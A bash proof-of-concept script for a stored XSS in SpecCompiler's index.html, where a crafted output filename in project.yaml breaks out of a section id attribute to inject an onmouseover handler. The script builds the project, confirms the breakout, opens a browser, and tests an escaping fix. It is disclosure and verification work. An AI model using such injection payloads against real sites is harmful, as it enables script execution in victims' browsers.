#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: stored XSS via unescaped section `id` in `index.html`
# CWE-79 (advisory: 11-stored-xss-section-id)
#
# `spec_id` (from the output filename) is inserted into id="doc-%s" without
# escaping. project.yaml is parsed as Markdown, so a straight quote must be
# encoded as &#34; (or &quot; / \") to survive (smart quotes otherwise).
# Use ONLY in an authorized lab.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/xss-sectionid-poc}"
LUA="${LUA:-lua5.4}"                      # usado só no passo 5 (opcional)

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Projeto com spec_id malicioso (aspa via &#34;)"
rm -rf "$WORK"; mkdir -p "$WORK/proj"; cd "$WORK/proj"
cat > project.yaml <<'YAML'
project:
  code: XSS
  name: stored XSS PoC (section id)
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: 'www/x&#34; onmouseover=&#34;alert(1)&#34; x=&#34;.html'
html5:
  standalone: true
YAML
printf '# Section id XSS\n\nTexto de exemplo.\n' > doc.md
cat project.yaml
echo "NOTE: use &#34; / &quot; / \\\" — a straight \" literal is smart-quoted by Pandoc."

hr "2. Build"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null || true
echo "--- o nome do arquivo gerado deve conter aspas RETAS ---"
ls build/www/ 2>/dev/null

hr "3. Evidência — o <section id=\"doc-...\"> quebrou no index.html"
if grep -oE '<section id="doc-[^>]*>' build/www/index.html | head -1; then
  echo ">>> CONFIRMADO: breakout no wrapper <section>"
else
  echo ">>> não encontrado"
fi
echo "index.html tem onmouseover: $(grep -c 'onmouseover="alert(1)"' build/www/index.html 2>/dev/null || echo 0)"

hr "4. Abrir no navegador (hover no corpo do documento)"
URL="file://$WORK/proj/build/www/index.html"
echo "URL: $URL"
echo "Passe o mouse sobre a área do documento para disparar o alert(1)."
opened=0
if [ "${NO_OPEN:-0}" = "1" ]; then
  echo "(NO_OPEN=1 — não abrindo automaticamente; abra a URL acima manualmente)"
else
  for b in firefox chromium google-chrome xdg-open; do
    if command -v "$b" >/dev/null 2>&1; then
      echo "abrindo com: $b"; "$b" "$URL" >/dev/null 2>&1 & opened=1; break
    fi
  done
  [ "$opened" = 1 ] || echo "(nenhum navegador encontrado — abra a URL acima manualmente)"
fi

hr "5. Validação da correção (escapar o spec_id)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$LUA" >/dev/null 2>&1; then
  echo "[skip] '$LUA' não encontrado — instale (apt install lua5.4) ou defina \$LUA=... ."
  echo "       Passo opcional; a reprodução (passos 1–3) não depende dele."
else
"$LUA" - <<'LUA'
local function esc(s)
  return (tostring(s or ""):gsub("[&<>\"]", { ["&"]="&amp;", ["<"]="&lt;", [">"]="&gt;", ['"']="&quot;" }))
end
local id = [[x" onmouseover="alert(1)" x="]]
local vuln  = string.format('<section id="doc-%s" class="doc-section">', id)
local fixed = string.format('<section id="doc-%s" class="doc-section">', esc(id))
print("vuln : "..vuln)
print("fixed: "..fixed)
print((fixed:find("onmouseover") and fixed:find("&quot;")) and "[PASS] id escapado (sem breakout)" or "[?]")
LUA
fi

hr "Done"
echo "Evidência: $WORK/proj/build/www/index.html"
echo "Cleanup:   rm -rf '$WORK'"
